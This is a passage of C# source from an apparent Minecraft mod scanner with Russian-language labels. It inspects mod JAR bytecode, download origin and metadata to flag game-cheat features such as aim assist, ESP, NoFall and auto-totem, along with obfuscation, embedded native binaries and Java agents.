                if (outer.Length == 1) return true;
                int sp = 0; for (int i = 0; i < parts.Length - 1; i++) if (parts[i].Length <= 2) sp++;
                if (sp >= 2) return true;
            }
            if (Regex.IsMatch(outer, "^[Il1]{4,}$") || Regex.IsMatch(outer, "^[O0o]{4,}$")) return true;
            foreach (char ch in className) if (ch > 127 || ch < 32) return true;
            return false;
        }

        private static void RunDetectionEngine(
            ModReport report, List<ParsedClass> classes, Dictionary<string, Dictionary<string, string>> refmap,
            List<string> accessWideners, List<string> nativeEntries, List<string> disguisedBinaries,
            List<string> hiddenNestedJars, List<string> manifestAnomalies, int nonLibClasses,
            int shortNameClasses, int missingSourceFileClasses, int zeroDateEntries, int totalEntries)
        {
            Dictionary<string, Finding> findings = new Dictionary<string, Finding>(StringComparer.Ordinal);
            HashSet<string> coreMixinTargets = new HashSet<string>(StringComparer.Ordinal);
            HashSet<string> allMixinTargets = new HashSet<string>(StringComparer.Ordinal);

            Action<string, string, string, string, string, string, string> addFinding =
                delegate(string id, string cat, string sev, string title, string desc, string conf, string ev)
                {
                    Finding f;
                    if (!findings.TryGetValue(id, out f))
                    {
                        f = new Finding(); f.Id = id; f.Category = cat; f.Severity = sev;
                        f.Title = title; f.Description = desc; f.Confidence = conf;
                        findings[id] = f;
                    }
                    else if (SevRank(sev) < SevRank(f.Severity)) f.Severity = sev;
                    if (!string.IsNullOrEmpty(ev) && !f.Evidence.Contains(ev) && f.Evidence.Count < 12) f.Evidence.Add(ev);
                };

            // Check suspicious Download Source (NTFS Zone.Identifier)
            if (!string.IsNullOrEmpty(report.DownloadSource))
            {
                string dlLow = report.DownloadSource.ToLowerInvariant();
                if (dlLow.Contains("yougame") || dlLow.Contains("blast.hk") || dlLow.Contains("nursultan") ||
                    dlLow.Contains("celestial") || dlLow.Contains("expensive") || dlLow.Contains("vape.gg") ||
                    dlLow.Contains("slinky.gg") || dlLow.Contains("doomsday") || dlLow.Contains("funpay") ||
                    dlLow.Contains("boze.dev") || dlLow.Contains("wurstclient") || dlLow.Contains("meteorclient"))
                {
                    addFinding("dl_cheat_site", "cheat", "high", "Скачан с чит-ресурса (Zone.Identifier)",
                        "NTFS-метка загрузки указывает на чит-сайт/форум.", "Высокая", report.DownloadSource);
                }
                else if (dlLow.Contains("cdn.discordapp.com") || dlLow.Contains("media.discordapp.net") ||
                         dlLow.Contains("mega.nz") || dlLow.Contains("t.me") || dlLow.Contains("disk.yandex") || dlLow.Contains("drive.google"))
                {
                    addFinding("cap_dl_unofficial", "capability", "low", "Скачан не с Modrinth/CurseForge (Zone.Identifier)",
                        "Файл загружен из мессенджера/файлообменника — обратите внимание при проверке.", "Средняя", report.DownloadSource);
                }
            }

            HashSet<string> boxExpandingClasses = new HashSet<string>(StringComparer.Ordinal);
            foreach (ParsedClass pc in classes)
            {
                if (McSymbols.IsLibraryClass(pc.ThisClass)) continue;
                bool expandsBox = pc.AllMethodRefs.Any(delegate(MemberRef x)
                {
                    return (x.Owner == "net/minecraft/class_238" || x.Owner.EndsWith("/Box") || x.Owner.EndsWith("/AABB")) &&
                           (x.Name == "method_1014" || x.Name == "method_1009" || x.Name == "expand" || x.Name == "inflate");
                });
                if (expandsBox)
                {
                    boxExpandingClasses.Add(pc.ThisClass);
                    boxExpandingClasses.Add(pc.ThisClass.Replace('/', '.'));
                }
            }
            foreach (ParsedClass pc in classes)
            {
                if (McSymbols.IsLibraryClass(pc.ThisClass) || boxExpandingClasses.Contains(pc.ThisClass)) continue;
                bool callsHelperExpand = pc.AllMethodRefs.Any(delegate(MemberRef x) { return boxExpandingClasses.Contains(x.Owner); });
                bool isMoveCollision = pc.AllMethodRefs.Any(delegate(MemberRef x) { return x.Name == "method_17835" || x.Name == "adjustMovementForCollisions"; });
                if (callsHelperExpand && !isMoveCollision)
                {
                    boxExpandingClasses.Add(pc.ThisClass);
                    boxExpandingClasses.Add(pc.ThisClass.Replace('/', '.'));
                }
            }

            bool allowOptExempt = (shortNameClasses == 0 && report.CustomInvokeDynamicCount == 0 && nativeEntries.Count == 0 && disguisedBinaries.Count == 0);
            foreach (KeyValuePair<string, Dictionary<string, string>> kv in refmap)
            {
                bool refOptExempt = allowOptExempt && IsTrustedOptimizationSource(kv.Key) && !boxExpandingClasses.Contains(kv.Key);
                foreach (KeyValuePair<string, string> m in kv.Value)
                    AnalyzeMixinTargetSignature(kv.Key, m.Key, m.Value, refOptExempt, addFinding, allMixinTargets, coreMixinTargets);
            }

            foreach (string aw in accessWideners)
            {
                foreach (string rawLine in aw.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
                {
                    string line = rawLine.Trim();
                    if (line.StartsWith("#") || line.Length == 0) continue;
                    if ((line.Contains("class_310") || line.Contains("Minecraft")) && (line.Contains("field_1752") || line.Contains("itemUseCooldown") || line.Contains("rightClickDelay")))
                        addFinding("fast_place", "cheat", "high", "Без задержки ПКМ", "AccessWidener открывает доступ к itemUseCooldown.", "Высокая", "AccessWidener: " + line);
                    if ((line.Contains("class_1309") || line.Contains("LivingEntity")) && (line.Contains("field_6228") || line.Contains("jumpingCooldown") || line.Contains("noJumpDelay")))
                        addFinding("no_jump_delay", "cheat", "medium", "Убирает задержку прыжка (NoJumpDelay)", "AccessWidener открывает доступ к jumpingCooldown (мелкий твик).", "Средняя", "AccessWidener: " + line);
                    if ((line.Contains("class_317") || line.Contains("class_9779") || line.Contains("RenderTickCounter")) && (line.Contains("field_1968") || line.Contains("field_1969") || line.Contains("field_51958") || line.Contains("tickTime") || line.Contains("tickDelta")))
                        addFinding("timer", "cheat", "high", "Меняет ход игрового таймера", "AccessWidener открывает доступ к RenderTickCounter.", "Высокая", "AccessWidener: " + line);
                }
            }

            List<string> totemClasses = new List<string>(), clickSlotClasses = new List<string>(), crystalClasses = new List<string>(), attackClasses = new List<string>();
            List<string> trigEntityClasses = new List<string>(), yawPitchClasses = new List<string>(), triggerCheckClasses = new List<string>(), depthDisableClasses = new List<string>(), entityLoopClasses = new List<string>();
            HashSet<string> jarSigMatched = new HashSet<string>(StringComparer.Ordinal);

            foreach (ParsedClass pc in classes)
            {
                if (McSymbols.IsLibraryClass(pc.ThisClass)) continue;

                // Check class path & string literals against our massive 240+ cheat signature database!
                string clsLow = pc.ThisClass.ToLowerInvariant();
                foreach (SigDef sig in SignatureDatabase.All)
                {
                    if (!sig.DiskScan) continue;
                    if (jarSigMatched.Count < 35 && clsLow.Contains(sig.Pattern) && (!sig.RequireBoundary || MatchesWordBoundary(clsLow, sig.Pattern)))
                    {
                        jarSigMatched.Add(sig.Pattern);
                        addFinding("sig_cls_" + sig.Group + "_" + sig.Pattern, "cheat", sig.Severity, sig.Label,
                            "Внутри JAR найден класс/пакет с характерным именем чит-модуля или клиента.", "Высокая", "Класс: " + pc.ThisClass);
                    }
                }
                foreach (string s in pc.AllStrings)
                {
                    if (s.Length < 5 || s.Length > 120) continue;
                    string sLow = s.ToLowerInvariant();
                    foreach (SigDef sig in SignatureDatabase.All)
                    {
                        if (!sig.RamScan || sig.Severity != "high") continue;
                        if (jarSigMatched.Count < 35 && !jarSigMatched.Contains(sig.Pattern) && sLow.Contains(sig.Pattern) && (!sig.RequireBoundary || MatchesWordBoundary(sLow, sig.Pattern)))
                        {
                            if (!sLow.Contains("debug.show_hitboxes") && !sLow.Contains("scaffolding"))
                            {
                                jarSigMatched.Add(sig.Pattern);
                                addFinding("sig_str_" + sig.Pattern, "cheat", "high", sig.Label + " (сигнатура в байткоде)",
                                    "В константах класса обнаружено явное упоминание чит-клиента или модуля.", "Высокая", pc.ThisClass + ": \"" + s + "\"");
                            }
                        }
                    }
                }

                foreach (string mt in pc.MixinTargetClasses) { allMixinTargets.Add(mt); if (McSymbols.IsCoreGameplayClass(mt)) coreMixinTargets.Add(mt); }
                if (pc.IsMixin) AnalyzeMixinClass(pc, refmap, allowOptExempt && !boxExpandingClasses.Contains(pc.ThisClass), addFinding, allMixinTargets, coreMixinTargets);

                bool clsReadsTotem = false, clsClicksSlot = false, clsRefsCrystal = false, clsCallsAttack = false, clsCallsInteractBlock = false;
                bool clsCreatesMovePacket = false, clsSendsPacket = false, clsHasCritOffset = false, clsHasTrig = false, clsHasLerpOrWrap = false;
                bool clsReadsEntityPos = false, clsSetsYawPitch = false, clsDisablesDepth = false, clsRefsEntity = false, clsRefsBlockEntityOrOre = false;
                bool clsCallsDoAttack = false, clsCallsDoItemUse = false, clsPressesKeyOrMouse = false, clsHasTimerDelay = false;
                bool clsRefsElytra = false, clsSendsStartFallFlying = false, clsRefsScreen = false, clsCallsIsKeyPressed = false;
                bool clsModifiesInput = false, clsCallsReflectLookup = false, clsCreatesOnGroundPacket = false, clsUsesBlockPosDown = false;
                bool clsReadsCrosshair = false, clsRefsEntityHit = false, clsChecksAttackCd = false, clsIteratesEntities = false;

                foreach (string rc in pc.ReferencedClasses)
                {
                    if (McSymbols.IsEndCrystalEntity(rc)) clsRefsCrystal = true;
                    if (McSymbols.IsAnyEntityLike(rc)) clsRefsEntity = true;
                    if (McSymbols.IsEntityHitResult(rc)) clsRefsEntityHit = true;
                    if (rc == "net/minecraft/class_2586" || rc == "net/minecraft/class_2595" || rc == "net/minecraft/class_2627" || rc == "net/minecraft/class_2611" || rc.Contains("BlockEntity") || rc.Contains("ChestBlockEntity") || rc.Contains("ShulkerBoxBlockEntity")) clsRefsBlockEntityOrOre = true;
                    if (rc == "net/minecraft/class_437" || rc.EndsWith("/Screen")) clsRefsScreen = true;
                }
                foreach (FieldInfo fi in pc.Fields)
                {
                    if (fi.Descriptor.Contains("class_1511") || fi.Descriptor.Contains("EndCrystal")) clsRefsCrystal = true;
                    if (fi.Descriptor.Contains("class_2586") || fi.Descriptor.Contains("BlockEntity")) clsRefsBlockEntityOrOre = true;
                }

                foreach (MethodInfo mi in pc.Methods)
                {
                    if (mi.Descriptor.Contains("class_1511") || mi.Descriptor.Contains("EndCrystal")) clsRefsCrystal = true;
                    if (mi.Descriptor.Contains("class_2586") || mi.Descriptor.Contains("BlockEntity")) clsRefsBlockEntityOrOre = true;
                    if (mi.Descriptor.Contains("class_1297") || mi.Descriptor.Contains("class_1309") || mi.Descriptor.Contains("class_1657")) clsRefsEntity = true;

                    foreach (double d in mi.NumericConstants)
                        if (Math.Abs(d - 0.0625) < 0.0005 || Math.Abs(d - 0.05) < 0.0005 || Math.Abs(d - 0.01) < 0.0002 || Math.Abs(d - 0.11) < 0.001 || Math.Abs(d - 0.001) < 0.0001 || (d > 1e-6 && d < 0.0002)) clsHasCritOffset = true;

                    foreach (FieldWriteOp fw in mi.FieldWrites)
                    {
                        MemberRef f = fw.Field;
                        if (McSymbols.IsItemUseCooldownField(f)) addFinding("fast_place", "cheat", "high", "Без задержки ПКМ", "Прямая запись в itemUseCooldown.", "Высокая", string.Format("{0}.{1}(): putfield {2}.{3} <- {4}", pc.ThisClass, mi.Name, f.Owner, f.Name, fw.ConstHint ?? "val"));
                        if (McSymbols.IsAttackCooldownField(f)) addFinding("no_attack_delay", "cheat", "high", "Убирает задержку атаки", "Прямая запись в attackCooldown / missTime.", "Высокая", string.Format("{0}.{1}(): putfield {2}.{3} <- {4}", pc.ThisClass, mi.Name, f.Owner, f.Name, fw.ConstHint ?? "val"));
                        if (McSymbols.IsBlockBreakCooldownField(f)) addFinding("fast_break", "cheat", "high", "Убирает задержку ломания блоков", "Прямая запись в blockBreakingCooldown.", "Высокая", string.Format("{0}.{1}(): putfield {2}.{3} <- {4}", pc.ThisClass, mi.Name, f.Owner, f.Name, fw.ConstHint ?? "val"));
                        if (McSymbols.IsJumpingCooldownField(f)) addFinding("no_jump_delay", "cheat", "medium", "Убирает задержку прыжка (NoJumpDelay)", "Прямая запись в jumpingCooldown (мелкий твик).", "Средняя", string.Format("{0}.{1}(): putfield {2}.{3} <- {4}", pc.ThisClass, mi.Name, f.Owner, f.Name, fw.ConstHint ?? "val"));
                        if (McSymbols.IsFlyingAbilityField(f)) addFinding("player_fly", "cheat", "high", "Включает полёт игрока", "Прямая запись в PlayerAbilities.flying / allowFlying.", "Высокая", string.Format("{0}.{1}(): putfield {2}.{3} <- {4}", pc.ThisClass, mi.Name, f.Owner, f.Name, fw.ConstHint ?? "val"));
                        if (McSymbols.IsNoClipField(f)) addFinding("block_collision", "cheat", "high", "Меняет коллизию блоков", "Прямая запись в Entity.noClip.", "Высокая", string.Format("{0}.{1}(): putfield {2}.{3} <- {4}", pc.ThisClass, mi.Name, f.Owner, f.Name, fw.ConstHint ?? "val"));
                        if (McSymbols.IsOnGroundPacketField(f)) addFinding("no_fall", "cheat", "high", "Подмена касания земли (NoFall)", "Перезапись флага onGround в пакете PlayerMoveC2SPacket.", "Высокая", string.Format("{0}.{1}(): putfield {2}.{3} <- {4}", pc.ThisClass, mi.Name, f.Owner, f.Name, fw.ConstHint ?? "val"));
                        if (McSymbols.IsYawPitchField(f)) clsSetsYawPitch = true;
                        if (McSymbols.IsRenderTickCounter(f.Owner) && (f.Descriptor == "F" || f.Descriptor == "J")) addFinding("timer", "cheat", "high", "Меняет ход игрового таймера", "Прямая запись в поля RenderTickCounter.", "Высокая", string.Format("{0}.{1}(): putfield {2}.{3}", pc.ThisClass, mi.Name, f.Owner, f.Name));
                        if (f.Owner == "net/minecraft/class_744" || f.Owner.EndsWith("/Input")) clsModifiesInput = true;
                    }

                    foreach (MemberRef f in mi.FieldReads)
                    {
                        if (McSymbols.IsTotemItemField(f)) clsReadsTotem = true;
                        if (McSymbols.IsEndCrystalItemField(f)) clsRefsCrystal = true;
                        if (McSymbols.IsElytraItemField(f)) clsRefsElytra = true;
                        if (McSymbols.IsStartFallFlyingField(f)) clsSendsStartFallFlying = true;
                        if (McSymbols.IsSwapOffhandAction(f)) clsClicksSlot = true;
                        if (McSymbols.IsDepthFuncNoTestField(f)) clsDisablesDepth = true;
                        if (McSymbols.IsCrosshairTargetField(f)) clsReadsCrosshair = true;
                    }

                    foreach (string nc in mi.NewClasses)
                    {
                        if (McSymbols.IsMovePacket(nc)) clsCreatesMovePacket = true;
                        if (nc == "net/minecraft/class_2828$class_5911" || nc.EndsWith("$OnGroundOnly") || nc.EndsWith("$StatusOnly")) clsCreatesOnGroundPacket = true;
                        if (McSymbols.IsClickSlotPacket(nc)) clsClicksSlot = true;
                        if (McSymbols.IsInteractBlockPacket(nc)) clsCallsInteractBlock = true;
                        if (McSymbols.IsInteractEntityPacket(nc)) clsCallsAttack = true;
                        if (nc == "java/awt/Robot")
                        {
                            addFinding("auto_click", "cheat", "high", "Автоклик", "Использование java.awt.Robot для эмуляции кликов.", "Высокая", pc.ThisClass + "." + mi.Name + "(): new java/awt/Robot");
                            addFinding("cap_os_input", "capability", "high", "Эмуляция системного ввода (Robot)", "Программное управление мышью/клавиатурой.", "Высокая", pc.ThisClass + "." + mi.Name + "()");
                        }
                    }

                    foreach (MemberRef m in mi.MethodCalls)
                    {
                        if (McSymbols.IsAttackEntityMethod(m)) clsCallsAttack = true;
                        if (McSymbols.IsDoAttackMethod(m)) clsCallsDoAttack = true;
                        if (McSymbols.IsDoItemUseMethod(m)) clsCallsDoItemUse = true;
                        if (McSymbols.IsClickSlotMethod(m)) clsClicksSlot = true;
                        if (McSymbols.IsInteractBlockMethod(m)) clsCallsInteractBlock = true;
                        if (McSymbols.IsSendPacketMethod(m)) clsSendsPacket = true;
                        if (McSymbols.IsTrigCall(m)) clsHasTrig = true;
                        if (McSymbols.IsLerpOrWrapCall(m)) clsHasLerpOrWrap = true;
                        if (McSymbols.IsEntityPosCall(m)) clsReadsEntityPos = true;
                        if (McSymbols.IsSetYawPitchMethod(m)) clsSetsYawPitch = true;
                        if (McSymbols.IsDisableDepthTestCall(m, mi)) clsDisablesDepth = true;
                        if (McSymbols.IsAttackCooldownProgressMethod(m)) clsChecksAttackCd = true;
                        if (McSymbols.IsWorldEntitiesMethod(m)) clsIteratesEntities = true;
                        if ((m.Owner == "net/minecraft/class_304" || m.Owner.EndsWith("/KeyBinding") || m.Owner.EndsWith("/KeyMapping")) && (m.Name == "method_1420" || m.Name == "method_1416" || m.Name == "onKeyPressed" || m.Name == "setKeyPressed" || m.Name == "click" || m.Name == "setDown")) clsPressesKeyOrMouse = true;
                        if ((m.Owner == "net/minecraft/class_312" || m.Owner.EndsWith("/Mouse") || m.Owner.EndsWith("/MouseHandler")) && (m.Name == "method_1601" || m.Name == "onMouseButton" || m.Name == "onPress")) clsPressesKeyOrMouse = true;
                        if ((m.Owner == "net/minecraft/class_3675" || m.Owner.EndsWith("/InputUtil") || m.Owner.EndsWith("/InputConstants")) && (m.Name == "method_15987" || m.Name == "isKeyPressed" || m.Name == "isKeyDown")) clsCallsIsKeyPressed = true;
                        if ((m.Owner == "java/lang/System" && (m.Name == "currentTimeMillis" || m.Name == "nanoTime")) || m.Owner.Contains("Random")) clsHasTimerDelay = true;
                        if ((m.Owner == "java/lang/Class" && (m.Name == "forName" || m.Name == "getDeclaredField" || m.Name == "getDeclaredMethod")) || (m.Owner.Contains("MethodHandles$Lookup") && (m.Name.StartsWith("find") || m.Name.StartsWith("unreflect")))) clsCallsReflectLookup = true;
                        if ((m.Owner == "net/minecraft/class_2338" || m.Owner.EndsWith("/BlockPos")) && (m.Name == "method_10074" || m.Name == "down" || m.Name == "below")) clsUsesBlockPosDown = true;
                        CheckCapabilitiesCall(pc.ThisClass, mi.Name, m, addFinding);
                    }
                }

                if (clsCreatesMovePacket && clsSendsPacket)
                {
                    addFinding("send_move_packets", "cheat", "high", "Сам отправляет пакеты движения", "Мод самостоятельно конструирует и отправляет PlayerMoveC2SPacket.", "Высокая", pc.ThisClass + ": new PlayerMoveC2SPacket + sendPacket");
                    if (clsHasCritOffset || clsCallsAttack) addFinding("auto_crit", "cheat", "high", "Автокрит", "Отправка пакетов смещения Y / onGround для критических ударов.", "Высокая", pc.ThisClass + ": PlayerMoveC2SPacket + Y-смещение/атака");
                    if (clsCreatesOnGroundPacket) addFinding("no_fall", "cheat", "high", "Подмена касания земли (NoFall)", "Отправка PlayerMoveC2SPacket$OnGroundOnly.", "Высокая", pc.ThisClass + ": new OnGroundOnly + sendPacket");
                }
                if ((clsCallsAttack || clsCallsDoAttack) && !pc.IsMixin) { attackClasses.Add(pc.ThisClass); addFinding("auto_attack", "cheat", "high", "Атакует без клика игрока", "Программный вызов attackEntity / doAttack / InteractEntityPacket.", "Высокая", pc.ThisClass + ": вызов атаки"); }
                if ((clsCallsDoAttack || clsCallsDoItemUse || clsPressesKeyOrMouse) && clsHasTimerDelay && !pc.IsMixin) addFinding("auto_click", "cheat", "high", "Автоклик", "Программная эмуляция кликов по таймеру.", "Высокая", pc.ThisClass + ": программный клик + таймер");
                if (clsSetsYawPitch && !pc.IsMixin) yawPitchClasses.Add(pc.ThisClass);
                if (clsHasTrig && (clsReadsEntityPos || clsRefsEntity)) trigEntityClasses.Add(pc.ThisClass);
                if (clsReadsCrosshair && clsRefsEntityHit && clsChecksAttackCd && !pc.IsMixin) triggerCheckClasses.Add(pc.ThisClass);
                if (clsDisablesDepth && !IsPureGuiClass(pc)) depthDisableClasses.Add(pc.ThisClass);
                if (clsIteratesEntities && clsRefsEntity && !IsPureGuiClass(pc) && !pc.IsMixin) entityLoopClasses.Add(pc.ThisClass);
                if (clsReadsCrosshair && clsRefsEntityHit && (clsCallsAttack || clsCallsDoAttack || clsPressesKeyOrMouse) && !pc.IsMixin)
                    addFinding("trigger_bot", "cheat", "high", "Триггербот (TriggerBot)", "Автоматическая атака при наведении прицела на сущность (crosshairTarget + EntityHitResult).", "Высокая", pc.ThisClass + ": crosshairTarget + EntityHitResult + click/attack");
                if (clsSetsYawPitch && clsHasTrig && (clsReadsEntityPos || clsRefsEntity))
                {
                    addFinding("head_rotation", "cheat", "high", "Поворот головы к существам", "Расчёт углов до сущностей (atan2/hypot) и запись setYaw/setPitch.", "Высокая", pc.ThisClass + ": EntityPos + atan2 + setYaw/setPitch");
                    if (clsHasLerpOrWrap) addFinding("aim_assist", "cheat", "high", "Наведение на цель", "Плавная интерполяция/доводка углов (lerp/wrapDegrees) к сущностям.", "Высокая", pc.ThisClass + ": lerp/wrapDegrees к сущности");
                }
                if (clsReadsTotem) totemClasses.Add(pc.ThisClass);
                if (clsClicksSlot) clickSlotClasses.Add(pc.ThisClass);
                if (clsReadsTotem && clsClicksSlot) addFinding("auto_totem", "cheat", "high", "Автототем", "Проверка TOTEM_OF_UNDYING + автоматический перенос через clickSlot/SWAP_OFFHAND.", "Высокая", pc.ThisClass + ": TOTEM_OF_UNDYING + clickSlot");
                if (clsRefsCrystal) crystalClasses.Add(pc.ThisClass);
                if (clsRefsCrystal && (clsCallsAttack || clsCallsInteractBlock)) addFinding("auto_crystal", "cheat", "high", "Автокристаллы", "Взаимодействие с EndCrystal + авто-атака/установка.", "Высокая", pc.ThisClass + ": EndCrystal + attack/interact");
                if (clsSendsStartFallFlying && clsSendsPacket) addFinding("elytra_spoof", "cheat", "high", "Подмена полёта на элитрах", "Отправка ClientCommandC2SPacket(START_FALL_FLYING).", "Высокая", pc.ThisClass + ": START_FALL_FLYING + sendPacket");
                else if (clsRefsElytra && clsClicksSlot && !pc.IsMixin) addFinding("elytra_spoof", "cheat", "high", "Подмена полёта на элитрах", "Автоматический свап элитр через clickSlot.", "Высокая", pc.ThisClass + ": Items.ELYTRA + clickSlot");
                if (clsDisablesDepth && clsRefsEntity && !IsPureGuiClass(pc)) addFinding("entity_esp", "cheat", "high", "Существа сквозь стены (ESP)", "Отключение теста глубины (disableDepthTest) при отрисовке сущностей.", "Высокая", pc.ThisClass + ": disableDepthTest + Entity");
                if (clsDisablesDepth && clsRefsBlockEntityOrOre && !IsPureGuiClass(pc)) addFinding("block_esp", "cheat", "high", "Блоки сквозь стены", "Отключение теста глубины при отрисовке BlockEntity (сундуки/шалкеры).", "Высокая", pc.ThisClass + ": disableDepthTest + BlockEntity");
                if (clsCallsInteractBlock && clsUsesBlockPosDown && !pc.IsMixin) addFinding("scaffold", "cheat", "high", "Автостроительство под себя (Scaffold)", "Автоустановка блоков под игрока (BlockPos.down + interactBlock).", "Высокая", pc.ThisClass + ": BlockPos.down + interactBlock");
                if (clsRefsScreen && clsCallsIsKeyPressed && (clsModifiesInput || clsPressesKeyOrMouse) && !pc.IsMixin) addFinding("inv_move", "cheat", "medium", "Движение в открытом инвентаре (InvMove)", "Чтение клавиш через InputUtil при открытом Screen.", "Средняя", pc.ThisClass + ": Screen + InputUtil.isKeyPressed");
                if (clsCallsReflectLookup)
                {
                    foreach (string s in pc.AllStrings)
                    {
                        if (s == "field_1752" || s == "itemUseCooldown" || s == "rightClickDelay") addFinding("fast_place", "cheat", "high", "Без задержки ПКМ", "Рефлексивный доступ к itemUseCooldown.", "Высокая", pc.ThisClass + ": Reflection -> \"" + s + "\"");
                        else if (s == "field_6228" || s == "jumpingCooldown" || s == "noJumpDelay") addFinding("no_jump_delay", "cheat", "medium", "Убирает задержку прыжка (NoJumpDelay)", "Рефлексивный доступ к jumpingCooldown (мелкий твик).", "Средняя", pc.ThisClass + ": Reflection -> \"" + s + "\"");
                        else if (s == "method_2918" || s == "attackEntity") addFinding("auto_attack", "cheat", "medium", "Атакует без клика игрока", "Рефлексивный доступ к attackEntity.", "Средняя", pc.ThisClass + ": Reflection -> \"" + s + "\"");
                    }
                }
                foreach (MemberRef m in pc.AllMethodRefs)
                    if (((m.Owner.Contains("FabricLoader") && m.Name == "getAllMods") || (m.Owner.Contains("ModMenu") && m.Name.Contains("Mod"))) && pc.IsMixin)
                        addFinding("mod_hider", "cheat", "high", "Скрытие чита из списка модов (Anti-SS)", "Mixin перехватывает список установленных модов.", "Высокая", pc.ThisClass + " -> " + m.Owner + "." + m.Name);
            }

            if (!findings.ContainsKey("auto_totem") && totemClasses.Count > 0 && clickSlotClasses.Count > 0 && attackClasses.Count > 0)
                addFinding("auto_totem", "cheat", "medium", "Автототем", "Связка TOTEM_OF_UNDYING и clickSlot в модуле с автоатакой.", "Средняя", totemClasses[0] + " + " + clickSlotClasses[0]);
            if (!findings.ContainsKey("auto_crystal") && crystalClasses.Count > 0 && attackClasses.Count > 0)
                addFinding("auto_crystal", "cheat", "medium", "Автокристаллы", "Связка EndCrystal и автоатаки.", "Средняя", crystalClasses[0] + " + " + attackClasses[0]);
            if (!findings.ContainsKey("aim_assist") && !findings.ContainsKey("head_rotation") && yawPitchClasses.Count > 0 && trigEntityClasses.Count > 0)
                addFinding("aim_assist", "cheat", "high", "Наведение на цель (AimAssist)", "Кросс-классовый расчёт углов (atan2 + EntityPos) и изменение yaw/pitch игрока.", "Высокая", trigEntityClasses[0] + " -> " + yawPitchClasses[0]);
            if (!findings.ContainsKey("trigger_bot") && triggerCheckClasses.Count > 0 && (attackClasses.Count > 0 || findings.ContainsKey("auto_attack") || findings.ContainsKey("auto_click")))
                addFinding("trigger_bot", "cheat", "high", "Триггербот (TriggerBot)", "Проверка прицела (crosshairTarget + EntityHitResult + cooldown) + программная атака.", "Высокая", triggerCheckClasses[0]);
            if (!findings.ContainsKey("entity_esp") && depthDisableClasses.Count > 0 && entityLoopClasses.Count > 0 && (findings.Count > 0 || shortNameClasses >= 5))
                addFinding("entity_esp", "cheat", "high", "Существа сквозь стены (EntityESP)", "Отключение теста глубины (disableDepthTest/ALWAYS_DEPTH_TEST) + обход сущностей мира.", "Высокая", depthDisableClasses[0] + " + " + entityLoopClasses[0]);
            if (nativeEntries.Count > 0 && (shortNameClasses >= 5 || report.CustomInvokeDynamicCount > 0))
                addFinding("native_obf_cheat", "cheat", "high", "Нативный обфусцированный мод/инжектор (DLL + обфускация)", "Внутри JAR встроен нативный бинарник вместе с обфускацией байткода (характерно для JNIC/гост-клиентов).", "Высокая", nativeEntries[0]);
            bool allTrustedOptClasses = allowOptExempt && nonLibClasses > 0;
            if (allTrustedOptClasses)
            {
                foreach (ParsedClass pc in classes)
                {
                    if (McSymbols.IsLibraryClass(pc.ThisClass)) continue;
                    if (!IsTrustedOptimizationSource(pc.ThisClass)) { allTrustedOptClasses = false; break; }
                }
            }
            if (coreMixinTargets.Count >= 6 && !(allTrustedOptClasses && findings.Count == 0))
            {
                List<string> sample = new List<string>();
                foreach (string t in coreMixinTargets) { sample.Add(McSymbols.FriendlyClassName(t)); if (sample.Count >= 8) break; }
                addFinding("many_hooks", "cheat", "high", "Много перехватов игры сразу",
                    string.Format("Mixin перехватывает сразу {0} ключевых классов геймплея/физики/сети.", coreMixinTargets.Count),
                    "Высокая", "Перехвачено (" + coreMixinTargets.Count + "): " + string.Join(", ", sample.ToArray()));
            }

            foreach (string t in allMixinTargets) { string fn = McSymbols.FriendlyClassName(t); if (!report.MixinTargets.Contains(fn)) report.MixinTargets.Add(fn); }
            report.MixinTargets.Sort(StringComparer.OrdinalIgnoreCase);

            foreach (string n in nativeEntries) addFinding("cap_native_file", "capability", "high", "Встроенный нативный бинарник (DLL/SO/EXE)", "Скомпилированный машинный код внутри JAR.", "Высокая", n);
            foreach (string d in disguisedBinaries) addFinding("cap_disguised_bin", "cheat", "high", "Скрытый исполняемый файл под видом ресурса", "Внутри ресурсов мода замаскирован .class, DLL/EXE или архив.", "Высокая", d);
            foreach (string h in hiddenNestedJars) addFinding("cap_hidden_jar", "capability", "high", "Скрытый вложенный JAR/ZIP архив", "Вложенный архив вне стандартного META-INF/jars.", "Высокая", h);
            foreach (string ma in manifestAnomalies) addFinding("cap_java_agent", "capability", "high", "Java Agent / Инструментация JVM", "Объявлен Premain-Class / Agent-Class.", "Высокая", ma);

            if (nonLibClasses >= 5)
            {
                double obfRatio = (double)shortNameClasses / (double)nonLibClasses;
                double noSrcRatio = (double)missingSourceFileClasses / (double)nonLibClasses;
                double zeroDateRatio = totalEntries > 0 ? (double)zeroDateEntries / (double)totalEntries : 0;
                if (obfRatio >= 0.35 || shortNameClasses >= 15)
                    addFinding("obf_names", "obfuscation", "high", "Сильная обфускация имён классов",
                        string.Format("Имена {0} из {1} классов ({2:F0}%) скрыты (a.class, net/a/a/a).", shortNameClasses, nonLibClasses, obfRatio * 100.0),
                        "Высокая", string.Format("Обфусцированных: {0}/{1} ({2:F0}%), даты 1980: {3:F0}%", shortNameClasses, nonLibClasses, obfRatio * 100.0, zeroDateRatio * 100.0));
                if (noSrcRatio >= 0.65 && shortNameClasses >= 5)
                    addFinding("obf_debug", "obfuscation", "medium", "Удалена отладочная информация (SourceFile)", "Вырезаны имена исходных файлов.", "Средняя", string.Format("Без SourceFile: {0}/{1}", missingSourceFileClasses, nonLibClasses));
            }
            if (report.CustomInvokeDynamicCount > 0) addFinding("obf_indy", "obfuscation", "high", "Обфускация вызовов через InvokeDynamic", "Нестандартные bootstrap-методы скрывают реальные вызовы.", "Высокая", "Кастомных bootstrap: " + report.CustomInvokeDynamicCount);
            if (report.UnparsedClasses > 0) addFinding("obf_corrupt", "obfuscation", "high", "Повреждённые / неразобранные .class файлы", "Нестандартная структура байткода или шифрование.", "Высокая", "Не разобрано классов: " + report.UnparsedClasses);

            // Metadata/filename check against full SignatureDatabase
            string metaComb = ((report.FileName ?? "") + " " + (report.ModName ?? "") + " " + (report.ModId ?? "")).ToLowerInvariant();
            foreach (SigDef sig in SignatureDatabase.All)
            {
                if (!sig.DiskScan || sig.Severity != "high") continue;
                if (metaComb.Contains(sig.Pattern) && (!sig.RequireBoundary || MatchesWordBoundary(metaComb, sig.Pattern)))
                {
                    addFinding("sig_metadata_" + sig.Pattern, "cheat", "high", "Сигнатура чита в метаданных: " + sig.Label,
                        string.Format("Имя файла или метаданные совпадают с «{0}».", sig.Pattern), "Высокая",
                        string.Format("Файл: {0}, Мод: {1} ({2})", report.FileName, report.ModName, report.ModId));
                    break;
                }
            }

